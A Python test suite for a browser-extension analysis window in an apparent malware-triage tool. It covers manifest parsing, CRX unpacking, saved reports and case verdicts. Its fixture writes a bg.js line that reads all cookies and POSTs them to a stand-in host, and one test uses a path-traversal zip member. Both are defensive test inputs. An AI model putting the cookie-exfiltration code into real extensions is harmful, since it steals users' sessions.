"""The Browser Extension window, from its own methods and what they now call.

Found on 1 Dec by driving the real window over the 394 store extensions in
`G:\\ext-corpus` and a set of awkward inputs (`G:\\ringforge-artifacts\\
ext-polish-20261201`). The screen, the saved file and the page agreed with the
engine on all 394. What was wrong was around them:

* the saved result was a copy of the screen, lists cut at eight, with none of
  the engine's categories;
* a failure left the previous extension on screen, and it was still what the
  Save buttons wrote;
* the Open buttons made the case folder before there was anything in it;
* a manifest with a UTF-8 BOM or a comment was refused, though Chrome reads
  both;
* a folder holding two extensions analysed the first alphabetically;
* a CRX's file list included the window's own temporary `extension.zip`.
"""

import io
import json
import shutil
import tempfile
import types
import unittest
import zipfile
from pathlib import Path

from static_triage_engine.extension_analysis import analyze_extension
from static_triage_engine.extension_source import (
    ExtensionSourceError,
    export_record,
    find_manifest,
    load_manifest,
    strip_json_comments,
    summary_fields,
    unpack,
)
from verdict.combine import categories_from_json, combine

MANIFEST = {
    "manifest_version": 3, "name": "Page Helper", "version": "1.2.0",
    "permissions": ["tabs", "storage", "cookies", "scripting", "alarms", "downloads",
                    "history", "bookmarks", "notifications", "webRequest"],
    "host_permissions": ["<all_urls>"],
    "background": {"service_worker": "bg.js"},
    "content_scripts": [{"matches": ["<all_urls>"], "js": ["content.js"]}],
}


def _write_extension(root: Path, manifest=None) -> Path:
    root.mkdir(parents=True, exist_ok=True)
    (root / "manifest.json").write_text(json.dumps(manifest or MANIFEST), encoding="utf-8")
    (root / "bg.js").write_text("chrome.cookies.getAll({}, c => fetch('https://x.example/', "
                                "{method: 'POST', body: JSON.stringify(c)}));", encoding="utf-8")
    (root / "content.js").write_text("document.title;", encoding="utf-8")
    return root


def _zip_of(folder: Path, prefix: str = "") -> bytes:
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w") as zf:
        for path in sorted(folder.rglob("*")):
            if path.is_file():
                zf.write(path, prefix + path.relative_to(folder).as_posix())
    return buffer.getvalue()


class ReadingTheManifest(unittest.TestCase):
    def setUp(self) -> None:
        self.root = Path(tempfile.mkdtemp())

    def tearDown(self) -> None:
        shutil.rmtree(self.root, ignore_errors=True)

    def test_a_bom_is_read_as_chrome_reads_it(self) -> None:
        path = self.root / "manifest.json"
        path.write_bytes(b"\xef\xbb\xbf" + json.dumps(MANIFEST).encode("utf-8"))
        self.assertEqual(load_manifest(path)["name"], "Page Helper")

    def test_comments_are_read_and_urls_inside_strings_are_kept(self) -> None:
        text = ('// top comment\n{ /* block */ "name": "x", // trailing\n'
                '"homepage_url": "https://example.com/a//b", "version": "1"}')
        path = self.root / "manifest.json"
        path.write_text(text, encoding="utf-8")
        manifest = load_manifest(path)
        self.assertEqual(manifest["homepage_url"], "https://example.com/a//b")
        self.assertEqual(strip_json_comments('"a//b" // c'), '"a//b" ')

    def test_a_broken_manifest_says_so(self) -> None:
        path = self.root / "manifest.json"
        path.write_text('{"name": "broken", "version": ', encoding="utf-8")
        with self.assertRaises(ExtensionSourceError):
            load_manifest(path)
        path.write_text("[1, 2]", encoding="utf-8")
        with self.assertRaises(ExtensionSourceError):
            load_manifest(path)

    def test_two_extensions_in_one_folder_are_refused_by_name(self) -> None:
        _write_extension(self.root / "a-first")
        _write_extension(self.root / "b-second")
        with self.assertRaises(ExtensionSourceError) as raised:
            find_manifest(self.root)
        self.assertIn("2 extensions", str(raised.exception))
        self.assertIn("a-first", str(raised.exception))
        self.assertIn("b-second", str(raised.exception))

    def test_the_shallowest_manifest_wins_over_a_helpers(self) -> None:
        ext = _write_extension(self.root / "ext")
        _write_extension(ext / "node_modules" / "helper")
        self.assertEqual(find_manifest(self.root), ext / "manifest.json")


class Unpacking(unittest.TestCase):
    def setUp(self) -> None:
        self.root = Path(tempfile.mkdtemp())
        self.ext = _write_extension(self.root / "src")

    def tearDown(self) -> None:
        shutil.rmtree(self.root, ignore_errors=True)

    def test_a_crx_of_either_version_unpacks_without_its_own_zip(self) -> None:
        payload = _zip_of(self.ext)
        v3 = b"Cr24" + (3).to_bytes(4, "little") + (0).to_bytes(4, "little") + payload
        pub, sig = b"P" * 8, b"S" * 16
        v2 = (b"Cr24" + (2).to_bytes(4, "little") + len(pub).to_bytes(4, "little")
              + len(sig).to_bytes(4, "little") + pub + sig + payload)
        for name, data in (("v3.crx", v3), ("v2.crx", v2)):
            with self.subTest(name=name):
                (self.root / name).write_bytes(data)
                dest = unpack(self.root / name, self.root / f"out-{name}")
                files = sorted(p.name for p in dest.rglob("*") if p.is_file())
                self.assertEqual(files, ["bg.js", "content.js", "manifest.json"])

    def test_a_corrupt_crx_and_an_unknown_type_are_refused(self) -> None:
        (self.root / "bad.crx").write_bytes(b"Cr24" + (3).to_bytes(4, "little") + (999).to_bytes(4, "little") + b"x")
        (self.root / "notes.txt").write_text("x", encoding="utf-8")
        for name in ("bad.crx", "notes.txt"):
            with self.subTest(name=name), self.assertRaises(ExtensionSourceError):
                unpack(self.root / name, self.root / "out")

    def test_a_member_naming_a_parent_folder_lands_nowhere(self) -> None:
        buffer = io.BytesIO()
        with zipfile.ZipFile(buffer, "w") as zf:
            zf.writestr("manifest.json", json.dumps(MANIFEST))
            zf.writestr("../escaped.txt", "outside")
        (self.root / "evil.zip").write_bytes(buffer.getvalue())
        dest = unpack(self.root / "evil.zip", self.root / "deep" / "out")
        self.assertTrue((dest / "manifest.json").is_file())
        self.assertFalse((self.root / "deep" / "escaped.txt").exists())


class WhatIsSaved(unittest.TestCase):
    def setUp(self) -> None:
        self.root = Path(tempfile.mkdtemp())
        self.ext = _write_extension(self.root / "ext")
        self.result = analyze_extension(self.ext, MANIFEST)
        self.record = export_record(source=self.ext, working_dir=self.ext,
                                    manifest_path=self.ext / "manifest.json", manifest=MANIFEST,
                                    result=self.result, file_inventory=["manifest.json", "bg.js"])

    def tearDown(self) -> None:
        shutil.rmtree(self.root, ignore_errors=True)

    def test_the_risk_fields_are_the_engines(self) -> None:
        summary = self.record["summary"]
        self.assertEqual(summary["risk_verdict"], self.result["verdict"])
        self.assertEqual(summary["risk_severity"], self.result["severity"])
        self.assertEqual(self.record["verdict"]["band"], self.result["band"])

    def test_the_permission_list_is_not_cut_at_eight(self) -> None:
        self.assertTrue(summary_fields(MANIFEST, list_limit=8)["permissions"].endswith(" ..."))
        self.assertIn("webRequest", self.record["summary"]["permissions"])
        self.assertFalse(self.record["summary"]["permissions"].endswith(" ..."))

    def test_the_categories_are_saved_and_band_again_to_the_same_verdict(self) -> None:
        cats = categories_from_json(self.record["categories"])
        self.assertEqual(len(cats), len(self.result["categories"]))
        again = combine({"extension": (cats, self.result["context_score"])})
        self.assertEqual(again["verdict"], self.result["verdict"])
        self.assertEqual(again["band"], self.result["band"])

    def test_the_keys_older_readers_use_are_kept(self) -> None:
        for key in ("source_path", "summary", "risk_notes", "file_inventory", "manifest", "manifest_text"):
            self.assertIn(key, self.record)


class _Var:
    def __init__(self, value="-"):
        self.value = value

    def get(self):
        return self.value

    def set(self, value):
        self.value = value


class _Text:
    def __init__(self):
        self.content = ""

    def configure(self, **_k):
        pass

    def insert(self, _where, text):
        self.content += text

    def delete(self, *_a):
        self.content = ""

    def get(self, *_a):
        return self.content


class TheWindowsOwnMethods(unittest.TestCase):
    def setUp(self) -> None:
        import gui.extension_window as ew

        self.ew = ew
        self.root = Path(tempfile.mkdtemp())
        self.cases = self.root / "cases"
        self.dialogs, self.opened = [], []
        self._saved = ew.messagebox
        ew.messagebox = types.SimpleNamespace(
            showwarning=lambda t, m="", **k: self.dialogs.append(("warning", m)),
            showerror=lambda t, m="", **k: self.dialogs.append(("error", m)),
            showinfo=lambda t, m="", **k: self.dialogs.append(("info", m)))

    def tearDown(self) -> None:
        self.ew.messagebox = self._saved
        shutil.rmtree(self.root, ignore_errors=True)

    def _window(self, case="ext-case", sample=""):
        W = self.ew.ExtensionAnalysisWindow
        w = types.SimpleNamespace(**{n: getattr(W, n) for n in dir(W) if n.isupper()})
        w._SUMMARY_VARS = W._SUMMARY_VARS
        w.parent = types.SimpleNamespace(case_var=_Var(case), sample_var=_Var(sample),
                                         case_root_var=_Var(str(self.cases)))
        w.current_file_inventory = []
        w._temp_dir = w.current_source = w.current_working_dir = None
        w.current_manifest_path = w.current_manifest = w.current_result = None
        for name in ("source_var", "status_var", "loaded_name_var", "risk_score_var", "file_count_var",
                     "risk_verdict_var", "risk_severity_var"):
            setattr(w, name, _Var())
        for _key, var in W._SUMMARY_VARS:
            setattr(w, var, _Var())
        w.risk_verdict_badge = w.risk_verdict_text = w.score_value_label = w.score_card = None
        w._file_listbox_widget = None
        w.preview_text, w.manifest_text, w.risk_text = _Text(), _Text(), _Text()
        w._bring_to_front = lambda: None
        for name in ("_analyze_selected", "_show_failure", "_populate_summary", "_populate_file_inventory",
                     "_populate_risk_notes", "_populate_manifest_text", "_save_latest_to_case",
                     "_build_export_data", "_build_html_report", "_current_case_name", "_get_case_dir",
                     "_get_report_dir", "_get_report_basename", "_open_latest_report", "_open_report_folder",
                     "_update_risk_visuals", "_set_text", "_set_file_list", "_cleanup_temp", "_preview_file",
                     "_read_file_preview"):
            setattr(w, name, types.MethodType(getattr(W, name), w))
        return w

    def _analyse(self, w, source):
        w.source_var.set(str(source))
        w._analyze_selected()

    def test_a_failure_after_a_success_clears_the_screen(self) -> None:
        w = self._window()
        self._analyse(w, _write_extension(self.root / "good"))
        self.assertEqual(w.name_var.get(), "Page Helper")
        broken = _write_extension(self.root / "broken")
        (broken / "manifest.json").write_text('{"name": ', encoding="utf-8")
        self._analyse(w, broken)

        self.assertEqual(w.name_var.get(), "-")
        self.assertEqual(w.risk_verdict_var.get(), "-")
        self.assertEqual(w.file_count_var.get(), "0")
        self.assertIsNone(w.current_manifest)
        self.assertTrue(w.status_var.get().startswith("Analysis failed: manifest.json is not valid JSON"))

    def test_what_is_saved_carries_the_engines_categories(self) -> None:
        w = self._window()
        self._analyse(w, _write_extension(self.root / "good"))
        saved = json.loads((self.cases / "ext-case" / "browser_extension_analysis"
                            / "browser_extension_analysis.json").read_text(encoding="utf-8"))
        self.assertTrue(saved["categories"])
        self.assertEqual(saved["verdict"]["verdict"], w.risk_verdict_var.get())
        self.assertIn("webRequest", saved["summary"]["permissions"])

    def test_the_open_buttons_create_nothing(self) -> None:
        w = self._window()
        w._open_latest_report()
        w._open_report_folder()
        self.assertFalse(self.cases.exists())
        self.assertEqual([kind for kind, _ in self.dialogs], ["info", "info"])

    # --- agreed by the user, 1 Dec ------------------------------------------

    def test_the_case_verdict_reads_the_extension(self) -> None:
        # All 394 store extensions' cases read "Insufficient Coverage" before.
        from static_triage_engine.combine_case import combine_case

        w = self._window()
        self._analyse(w, _write_extension(self.root / "good"))
        case = combine_case(self.cases / "ext-case", write_output=False)
        self.assertEqual(case["verdict"], w.risk_verdict_var.get())
        self.assertEqual(case["modules_run"], ["extension"])

    def test_a_file_saved_before_the_categories_bands_on_its_manifest(self) -> None:
        from static_triage_engine.combine_case import combine_case

        folder = self.cases / "old-case" / "browser_extension_analysis"
        folder.mkdir(parents=True)
        (folder / "browser_extension_analysis.json").write_text(
            json.dumps({"summary": {"risk_verdict": "Needs Review"}, "manifest": MANIFEST}),
            encoding="utf-8")
        case = combine_case(self.cases / "old-case", write_output=False)
        self.assertEqual(case["modules_run"], ["extension"])
        self.assertFalse(case["coverage_complete"])  # the source scan is not there

    def test_an_extension_does_not_join_the_loaded_samples_case(self) -> None:
        from static_triage_engine.run_progress import case_name_for

        sample = "C:/samples/default-browser-agent_f17f02d7.exe"
        sample_case = case_name_for("default-browser-agent_f17f02d7")
        (self.cases / sample_case).mkdir(parents=True)
        w = self._window(case=sample_case, sample=sample)
        self._analyse(w, _write_extension(self.root / "page-helper"))

        self.assertEqual(list((self.cases / sample_case).iterdir()), [])
        self.assertTrue((self.cases / "page-helper" / "browser_extension_analysis").is_dir())

    def test_in_a_typed_shared_case_it_is_banded_apart(self) -> None:
        from static_triage_engine.combine_case import combine_case

        w = self._window(case="Incident 42")
        self._analyse(w, _write_extension(self.root / "good"))
        static = {"overall_score": 0, "verdict": "No Indicators Found"}
        (self.cases / "Incident 42" / "summary.json").write_text(json.dumps(static), encoding="utf-8")
        case = combine_case(self.cases / "Incident 42", write_output=False)

        self.assertEqual(case["banded_apart"], ["extension"])
        self.assertEqual(case["extension"]["verdict"], w.risk_verdict_var.get())
        self.assertNotIn("extension", {e["module"] for e in case["evidence"]})

    def test_a_manifest_with_a_bom_is_analysed(self) -> None:
        ext = _write_extension(self.root / "bom")
        (ext / "manifest.json").write_bytes(b"\xef\xbb\xbf" + json.dumps(MANIFEST).encode("utf-8"))
        w = self._window()
        self._analyse(w, ext)
        self.assertEqual(w.name_var.get(), "Page Helper")
        self.assertEqual(self.dialogs, [])

    # --- agreed by the user, 2 Dec -------------------------------------------
    #
    # Every extension case was listed in the launcher as "not combined yet":
    # this window never saved a case verdict, and only the Unified Report did.

    def _saved_verdict(self, case="ext-case"):
        path = self.cases / case / "combined_verdict.json"
        return json.loads(path.read_text(encoding="utf-8")) if path.is_file() else None

    def test_an_analysis_saves_the_case_verdict_the_launcher_lists(self) -> None:
        from verdict.saved_cases import saved_case

        w = self._window()
        self._analyse(w, _write_extension(self.root / "good"))
        saved = self._saved_verdict()
        self.assertIsNotNone(saved)
        self.assertEqual(saved["verdict"], w.risk_verdict_var.get())
        self.assertEqual(saved["modules_run"], ["extension"])
        self.assertTrue((self.cases / "ext-case" / "metadata" / "combined_verdict.json").is_file())
        self.assertEqual(saved_case(self.cases / "ext-case")["verdict"], saved["verdict"])
        self.assertTrue(w.status_var.get().endswith(f"; case verdict saved: {saved['verdict']}"))

    def test_a_failed_analysis_saves_no_verdict(self) -> None:
        broken = _write_extension(self.root / "broken")
        (broken / "manifest.json").write_text('{"name": ', encoding="utf-8")
        w = self._window()
        self._analyse(w, broken)
        self.assertIsNone(self._saved_verdict())

    def test_beside_a_sample_the_saved_headline_stays_the_samples(self) -> None:
        from static_triage_engine.combine_case import combine_case

        case = self.cases / "Incident 42"
        case.mkdir(parents=True)
        (case / "summary.json").write_text(
            json.dumps({"overall_score": 0, "verdict": "No Indicators Found"}), encoding="utf-8")
        before = combine_case(case, write_output=False)["verdict"]
        w = self._window(case="Incident 42")
        self._analyse(w, _write_extension(self.root / "good"))

        saved = self._saved_verdict("Incident 42")
        self.assertEqual(saved["verdict"], before)
        self.assertEqual(saved["banded_apart"], ["extension"])
        self.assertEqual(saved["extension"]["verdict"], w.risk_verdict_var.get())


if __name__ == "__main__":
    unittest.main()
